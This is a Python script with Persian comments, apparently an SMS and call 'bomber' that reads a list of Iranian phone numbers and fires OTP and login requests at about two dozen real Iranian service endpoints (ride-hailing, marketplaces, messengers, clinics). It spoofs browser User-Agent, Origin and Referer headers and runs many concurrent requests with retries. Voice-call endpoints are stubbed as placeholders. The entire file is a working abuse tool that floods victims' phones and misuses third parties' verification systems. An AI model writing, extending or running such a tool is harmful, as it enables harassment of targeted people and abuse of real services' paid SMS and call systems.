#!/usr/bin/env python3
# sms_tool.py — موتور ارسال پشت‌سرهم با کنترل نرخ
# Python 3.10+
# pip install aiohttp
# اجرا: python sms_tool.py --phones numbers.txt
# فقط نمایش درخواست‌ها: python sms_tool.py --phones numbers.txt --dry-run

from __future__ import annotations

import argparse
import asyncio
import json
import logging
import random
import re
import signal
import sys
import time
from collections import defaultdict
from dataclasses import asdict, dataclass, field
from pathlib import Path
from typing import Any, Callable, Iterable
from urllib.parse import urlencode

import aiohttp

log = logging.getLogger("sms.tool")

# ---------------------------------------------------------------- تنظیمات پایه

CONCURRENCY = 60          # سقف درخواست هم‌زمان در کل اجرا
PER_HOST_LIMIT = 4        # سقف اتصال هم‌زمان به هر دامنه
TIMEOUT_S = 12.0
ATTEMPTS = 2              # تعداد کل تلاش‌ها، نه تعداد retry
BACKOFF_BASE = 0.35
BACKOFF_CAP = 6.0

DEFAULT_RATE = 12.0       # درخواست بر ثانیه به‌ازای هر provider
DEFAULT_BURST = 20.0      # ظرفیت انفجار هر provider

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 "
    "(KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
]

RETRYABLE_STATUS = frozenset({408, 425, 429, 500, 502, 503, 504})

# ------------------------------------------------------------ شماره تلفن

_MSISDN_RE = re.compile(r"^\d{10}$")


def canonical(phone: str) -> str:
    """هر شکل شماره را به +989XXXXXXXXX تبدیل می‌کند یا ValueError می‌دهد."""
    p = re.sub(r"[\s\-()]", "", phone)
    if p.startswith("00"):
        p = "+" + p[2:]
    if p.startswith("+98"):
        rest = p[3:]
    elif p.startswith("98") and len(p) == 12:
        rest = p[2:]
    elif p.startswith("0") and len(p) == 11:
        rest = p[1:]
    elif len(p) == 10:
        rest = p
    else:
        raise ValueError(f"شماره نامعتبر: {phone!r}")
    if not _MSISDN_RE.match(rest) or not rest.startswith("9"):
        raise ValueError(f"شماره نامعتبر: {phone!r}")
    return "+98" + rest


def _intl(phone: str) -> str:
    return canonical(phone)


def _cc(phone: str) -> str:
    return canonical(phone)[3:]


def _local(phone: str) -> str:
    return "0" + canonical(phone)[3:]


# ------------------------------------------------------------ تشخیص خطا در بدنه

_ERR_KEYS = ("error", "errors", "errorCode", "error_code", "errorMessage", "error_message")
_FAIL_FLAGS = ("success", "ok", "accepted")


def _decode(raw: bytes) -> Any:
    if not raw:
        return None
    try:
        return json.loads(raw)
    except (ValueError, UnicodeDecodeError):
        return raw[:400].decode("utf-8", "replace") or None


def _default_error(status: int, body: Any) -> str | None:
    """HTTP 200 با بدنه‌ی خطا را هم خطا می‌شمارد."""
    if status >= 400:
        detail = ""
        if isinstance(body, str):
            detail = body[:200]
        elif body is not None:
            detail = json.dumps(body, ensure_ascii=False)[:200]
        return f"http {status} {detail}".strip()
    if isinstance(body, dict):
        for key in _ERR_KEYS:
            val = body.get(key)
            if val:
                return f"{key}={val}"[:200]
        for key in _FAIL_FLAGS:
            if body.get(key) is False:
                return f"{key}=false"
    return None


def _backoff(attempt: int) -> float:
    return min(BACKOFF_CAP, BACKOFF_BASE * (2**attempt)) + random.uniform(0.0, 0.25)


def _parse_retry_after(value: str | None) -> float | None:
    if not value:
        return None
    try:
        return max(0.0, float(value.strip()))
    except ValueError:
        return None


# ------------------------------------------------------------------ داده‌ها


@dataclass(slots=True)
class Provider:
    key: str
    url: str
    method: str = "POST"
    headers: dict[str, str] = field(default_factory=dict)
    payload_fn: Callable[[str, str], dict] | None = None
    params_fn: Callable[[str, str], dict] | None = None
    body: str = "json"                  # "json" | "form" | "none"
    kind: str = "sms"                   # "sms" | "call"
    configured: bool = True             # False = URL واقعی ندارد
    rate: float = DEFAULT_RATE
    burst: float = DEFAULT_BURST
    error_fn: Callable[[int, Any], str | None] | None = None
    code: str = "123456"


@dataclass(slots=True)
class Result:
    provider: str
    ok: bool
    status: int | None = None
    error: str | None = None
    latency_ms: float = 0.0
    kind: str = "sms"
    skipped: bool = False
    phone: str = ""


# --------------------------------------------------------------- محدودکننده‌ها


class TokenBucket:
    """سقف نرخ به‌ازای هر provider؛ اجازه‌ی انفجار تا اندازه‌ی capacity را می‌دهد."""

    def __init__(self, rate: float, capacity: float) -> None:
        self.rate = max(rate, 0.1)
        self.capacity = max(capacity, 1.0)
        self._tokens = self.capacity
        self._ts = time.monotonic()
        self._lock = asyncio.Lock()

    async def acquire(self, n: float = 1.0) -> None:
        while True:
            async with self._lock:
                now = time.monotonic()
                self._tokens = min(self.capacity, self._tokens + (now - self._ts) * self.rate)
                self._ts = now
                if self._tokens >= n:
                    self._tokens -= n
                    return
                wait = (n - self._tokens) / self.rate
            await asyncio.sleep(wait)


class CircuitBreaker:
    """بعد از چند شکست پشت‌سرهم، provider را برای مدتی رد می‌کند."""

    def __init__(self, threshold: int = 4, cooldown: float = 60.0) -> None:
        self.threshold = threshold
        self.cooldown = cooldown
        self._failures = 0
        self._opened_at = 0.0

    def is_open(self) -> bool:
        if self._failures < self.threshold:
            return False
        return (time.monotonic() - self._opened_at) < self.cooldown

    def record_success(self) -> None:
        self._failures = 0
        self._opened_at = 0.0

    def record_failure(self) -> None:
        self._failures += 1
        if self._failures >= self.threshold:
            self._opened_at = time.monotonic()


# ------------------------------------------------------------------ ساخت درخواست


def build_request(p: Provider, phone: str) -> dict[str, Any]:
    url = p.url
    if p.params_fn:
        url = f"{url}?{urlencode(p.params_fn(phone, p.code))}"

    headers = {"User-Agent": random.choice(USER_AGENTS), "Accept": "*/*"}
    headers.update(p.headers)

    kwargs: dict[str, Any] = {}
    if p.method.upper() == "POST" and p.payload_fn is not None:
        body = p.payload_fn(phone, p.code)
        if p.body == "json":
            kwargs["json"] = body
        else:
            kwargs["data"] = body
    return {"url": url, "headers": headers, "kwargs": kwargs}


# ---------------------------------------------------------------------- موتور


class SmsEngine:
    def __init__(self, providers: Iterable[Provider], concurrency: int = CONCURRENCY) -> None:
        self.providers = list(providers)
        self._concurrency = concurrency
        self._sem = asyncio.Semaphore(concurrency)
        self._session: aiohttp.ClientSession | None = None
        self._buckets = {p.key: TokenBucket(p.rate, p.burst) for p in self.providers}
        self._breakers = {p.key: CircuitBreaker() for p in self.providers}

    async def __aenter__(self) -> "SmsEngine":
        connector = aiohttp.TCPConnector(
            limit=self._concurrency,
            limit_per_host=PER_HOST_LIMIT,
            ttl_dns_cache=300,
        )
        self._session = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=TIMEOUT_S),
            connector=connector,
            cookie_jar=aiohttp.DummyCookieJar(),
        )
        return self

    async def __aexit__(self, *exc: Any) -> None:
        if self._session is not None:
            await self._session.close()
            self._session = None

    async def fire(self, p: Provider, phone: str) -> Result:
        breaker = self._breakers[p.key]
        if breaker.is_open():
            return Result(p.key, False, error="circuit_open", kind=p.kind, skipped=True, phone=phone)

        session = self._session
        if session is None:
            raise RuntimeError("SmsEngine باید داخل async with اجرا شود")

        await self._buckets[p.key].acquire()
        req = build_request(p, phone)
        check = p.error_fn or _default_error

        last_error: str | None = None
        last_status: int | None = None
        last_latency = 0.0

        for attempt in range(ATTEMPTS):
            started = time.perf_counter()
            fatal = True
            wait = 0.0
            try:
                async with self._sem:
                    async with session.request(
                        p.method, req["url"], headers=req["headers"], **req["kwargs"]
                    ) as resp:
                        raw = await resp.read()
                        status = resp.status
                        body = _decode(raw)
                        retry_after = _parse_retry_after(resp.headers.get("Retry-After"))
                        latency = (time.perf_counter() - started) * 1000
                        last_status = status
                        last_latency = latency

                        err = check(status, body)
                        if err is None:
                            breaker.record_success()
                            return Result(p.key, True, status, None, latency, p.kind, phone=phone)

                        last_error = err
                        fatal = status not in RETRYABLE_STATUS
                        wait = retry_after if retry_after is not None else _backoff(attempt)
            except (aiohttp.ClientError, asyncio.TimeoutError, OSError) as exc:
                last_latency = (time.perf_counter() - started) * 1000
                last_error = type(exc).__name__
                fatal = False
                wait = _backoff(attempt)

            if fatal or attempt == ATTEMPTS - 1:
                break
            await asyncio.sleep(wait)

        breaker.record_failure()
        return Result(p.key, False, last_status, last_error, last_latency, p.kind, phone=phone)


# ================================================================ APIهای ایرانی


def _j2(phone: str, code: str) -> dict:
    return {"phone": phone, "otp": code}


PROVIDERS_IR: list[Provider] = [
    Provider("snapp", "https://app.snapp.taxi/api/api-passenger-oauth/v2/otp",
             headers={"Origin": "https://app.snapp.taxi", "Referer": "https://app.snapp.taxi/"},
             payload_fn=lambda ph, c: {"cellphone": _cc(ph)}),
    Provider("divar", "https://api.divar.ir/v5/auth/authenticate",
             headers={"Origin": "https://divar.ir", "Referer": "https://divar.ir/"},
             payload_fn=lambda ph, c: {"phone": _local(ph)}),
    Provider("tapsi", "https://api.tapsi.cab/api/v2/user",
             headers={"Origin": "https://tapsi.cab"},
             payload_fn=lambda ph, c: {"credential": {"phoneNumber": _local(ph), "role": "DRIVER"},
                                       "otpOption": "SMS"}),
    Provider("alibaba", "https://www.alibaba.ir/api/v1/auth/otp", payload_fn=_j2),
    Provider("snapptrip", "https://api.snapptrip.com/v1/auth/otp", payload_fn=_j2),
    Provider("lendo", "https://api.lendo.ir/api/customer/auth/send-otp",
             headers={"Origin": "https://lendo.ir"},
             payload_fn=lambda ph, c: {"mobile": _local(ph)}),
    Provider("basalam", "https://auth.basalam.com/otp-request",
             payload_fn=lambda ph, c: {"mobile": _local(ph)}),
    Provider("sheypoor", "https://www.sheypoor.com/api/v10.0.0/auth/send",
             headers={"Origin": "https://www.sheypoor.com", "Referer": "https://www.sheypoor.com/"},
             payload_fn=lambda ph, c: {"username": _local(ph)}),
    Provider("torob", "https://api.torob.com/a/phone/send-pin/", method="GET",
             headers={"Referer": "https://torob.com/"},
             params_fn=lambda ph, c: {"phone_number": _local(ph)}),
    Provider("banimode", "https://mobapi.banimode.com/api/v2/auth/request",
             payload_fn=lambda ph, c: {"phone": _local(ph)}),
    Provider("khanoumi", "https://www.khanoumi.com/accounts/sendotp",
             headers={"Origin": "https://www.khanoumi.com"},
             payload_fn=lambda ph, c: {"mobile": _local(ph)}),
    Provider("okala", "https://api-react.okala.com/C/CustomerAccount/OTPRegister",
             payload_fn=lambda ph, c: {"mobile": _local(ph), "deviceTypeCode": 0,
                                       "confirmTerms": True, "notRobot": False}),
    Provider("gap", "https://core.gap.im/v1/user/add.json", method="GET",
             params_fn=lambda ph, c: {"mobile": _intl(ph)}),
    Provider("shad", "https://shadmessenger12.iranlms.ir/",
             payload_fn=lambda ph, c: {"phone_number": _intl(ph), "send_type": "SMS"}),
    Provider("rubika", "https://messengerg2c4.iranlms.ir/",
             payload_fn=lambda ph, c: {"phone_number": _intl(ph), "send_type": "SMS"}),
    Provider("fidibo", "https://fidibo.com/user/login-by-sms", body="form",
             headers={"Origin": "https://fidibo.com", "Referer": "https://fidibo.com/"},
             payload_fn=lambda ph, c: {"mobile": _local(ph)}),
    Provider("taaghche", "https://gw.taaghche.com/v4/site/auth/login",
             headers={"Origin": "https://taaghche.com", "Referer": "https://taaghche.com/"},
             payload_fn=lambda ph, c: {"mobile": _local(ph)}),
    Provider("namava", "https://www.namava.ir/api/v1.0/accounts/send-otp", payload_fn=_j2),
    Provider("filmnet", "https://filmnet.ir/api/auth/otp", payload_fn=_j2),
    Provider("drdr", "https://drdr.ir/api/registerEnrollment/sendDisposableCode",
             body="none", params_fn=lambda ph, c: {"phoneNumber": _intl(ph),
                                                   "userType": "PATIENT"}),
    Provider("nobat", "https://nobat.ir/api/public/patient/login/phone", body="form",
             payload_fn=lambda ph, c: {"mobile": _local(ph)}),
    Provider("bimito", "https://api.bimito.com/v1/auth/otp", payload_fn=_j2),
    Provider("azki", "https://api.azki.com/api/v1/auth/otp", payload_fn=_j2),
]


# ================================================================ Call Bomber
# آدرس‌های واقعی هنوز پر نشده‌اند؛ configured=False یعنی تا پر شدن در آمار نمی‌آیند.

CALL_PROVIDERS_IR: list[Provider] = [
    Provider(k, f"https://FILL.{d}/api/voice-call/", kind="call", configured=False,
             payload_fn=fn)
    for k, d, fn in [
        ("digikala_call", "digikala.com", lambda ph, c: {"phone": _local(ph)}),
        ("alibaba_call", "alibaba.ir", lambda ph, c: {"phone": _local(ph)}),
        ("namava_call", "namava.ir", lambda ph, c: {"mobile": _local(ph)}),
        ("trip_call", "trip.ir", lambda ph, c: {"phone": _local(ph)}),
        ("snapp_call", "snapp.taxi", lambda ph, c: {"cellphone": _cc(ph)}),
        ("paclean_call", "paclean.com", lambda ph, c: {"phone": _local(ph)}),
        ("novinbook_call", "novinbook.ir", lambda ph, c: {"phone": _local(ph)}),
        ("azki_call", "azki.com", lambda ph, c: {"mobile": _local(ph)}),
        ("ragham_call", "ragham.com", lambda ph, c: {"phone": _local(ph)}),
    ]
]


# ================================================================ ورودی و انتخاب


def load_phones(path: Path) -> list[str]:
    if not path.exists():
        raise SystemExit(f"فایل پیدا نشد: {path}")
    seen: set[str] = set()
    out: list[str] = []
    bad: list[str] = []
    with path.open(encoding="utf-8") as fh:
        for line in fh:
            raw = line.strip()
            if not raw or raw.startswith("#"):
                continue
            try:
                num = canonical(raw)
            except ValueError:
                bad.append(raw)
                continue
            if num in seen:
                continue
            seen.add(num)
            out.append(num)
    if bad:
        log.warning("%d شماره نامعتبر رد شد: %s", len(bad), ", ".join(bad[:5]))
    return out


def select_providers(args: argparse.Namespace) -> list[Provider]:
    pool = list(PROVIDERS_IR) + list(CALL_PROVIDERS_IR)
    if args.mode == "sms":
        pool = [p for p in pool if p.kind == "sms"]
    elif args.mode == "call":
        pool = [p for p in pool if p.kind == "call"]

    missing = [p.key for p in pool if not p.configured]
    if missing:
        log.warning("بدون URL واقعی، حذف شد: %s", ", ".join(missing))
    pool = [p for p in pool if p.configured]

    if args.providers:
        wanted = {s.strip() for s in args.providers.split(",") if s.strip()}
        pool = [p for p in pool if p.key in wanted]

    if not pool:
        raise SystemExit("هیچ providerی انتخاب نشد.")
    return pool


# ================================================================== اجراکننده


def dry_run(phones: list[str], providers: list[Provider]) -> None:
    for phone in phones:
        print(f"\n{phone}")
        for p in providers:
            req = build_request(p, phone)
            print(f"  {p.key:<16} {p.method:<4} {req['url']}")
            payload = req["kwargs"].get("json") or req["kwargs"].get("data")
            if payload:
                print(f"      body: {json.dumps(payload, ensure_ascii=False)}")


async def run(phones: list[str], providers: list[Provider], args: argparse.Namespace) -> list[Result]:
    queue: asyncio.Queue[tuple[str, Provider]] = asyncio.Queue()
    for phone in phones:
        for p in providers:
            queue.put_nowait((phone, p))

    total = queue.qsize()
    done = 0
    results: list[Result] = []
    stop = asyncio.Event()

    loop = asyncio.get_running_loop()
    try:
        loop.add_signal_handler(signal.SIGINT, stop.set)
    except NotImplementedError:
        pass

    log_fh = open(args.log, "a", encoding="utf-8") if args.log else None
    try:
        async with SmsEngine(providers, concurrency=args.concurrency) as eng:

            async def worker() -> None:
                nonlocal done
                while not stop.is_set():
                    try:
                        phone, p = queue.get_nowait()
                    except asyncio.QueueEmpty:
                        return
                    res = await eng.fire(p, phone)
                    results.append(res)
                    done += 1
                    if log_fh is not None:
                        log_fh.write(json.dumps(asdict(res), ensure_ascii=False) + "\n")
                        log_fh.flush()
                    if args.progress and done % args.progress == 0:
                        print(f"  {done}/{total}", file=sys.stderr)

            workers = [asyncio.create_task(worker()) for _ in range(args.workers)]
            await asyncio.gather(*workers)
    finally:
        if log_fh is not None:
            log_fh.close()

    return results


def summarize(results: list[Result]) -> None:
    by_provider: dict[str, list[Result]] = defaultdict(list)
    for r in results:
        by_provider[r.provider].append(r)

    print("\nprovider          ok/total   skip   p50ms")
    for key in sorted(by_provider):
        items = by_provider[key]
        ok = sum(1 for r in items if r.ok)
        skipped = sum(1 for r in items if r.skipped)
        lats = sorted(r.latency_ms for r in items if not r.skipped)
        p50 = lats[len(lats) // 2] if lats else 0.0
        print(f"  {key:<16} {ok:>3}/{len(items):<5} {skipped:>4} {p50:>7.0f}")

    ok = sum(1 for r in results if r.ok)
    skipped = sum(1 for r in results if r.skipped)
    print(f"\nمجموع: {ok}/{len(results)} موفق، {skipped} رد شده")


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="ارسال OTP به شکل پشت‌سرهم")
    ap.add_argument("--phones", required=True, help="فایل شماره‌ها، خطی")
    ap.add_argument("--mode", choices=["sms", "call", "both"], default="sms")
    ap.add_argument("--providers", help="فیلتر با کاما: snapp,divar")
    ap.add_argument("--limit", type=int, default=0, help="سقف تعداد شماره")
    ap.add_argument("--concurrency", type=int, default=CONCURRENCY)
    ap.add_argument("--workers", type=int, default=CONCURRENCY * 2)
    ap.add_argument("--log", help="مسیر فایل JSONL برای ثبت هر درخواست")
    ap.add_argument("--progress", type=int, default=200, help="هر چند درخواست یک خط")
    ap.add_argument("--dry-run", action="store_true", help="فقط چاپ درخواست‌ها")
    args = ap.parse_args(argv)

    logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s")

    phones = load_phones(Path(args.phones))
    if args.limit:
        phones = phones[: args.limit]
    if not phones:
        raise SystemExit("هیچ شماره‌ی معتبری در فایل نبود.")

    providers = select_providers(args)

    if args.dry_run:
        dry_run(phones[:1], providers)
        return 0

    log.info("%d شماره × %d provider = %d درخواست",
             len(phones), len(providers), len(phones) * len(providers))

    results = asyncio.run(run(phones, providers, args))
    summarize(results)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
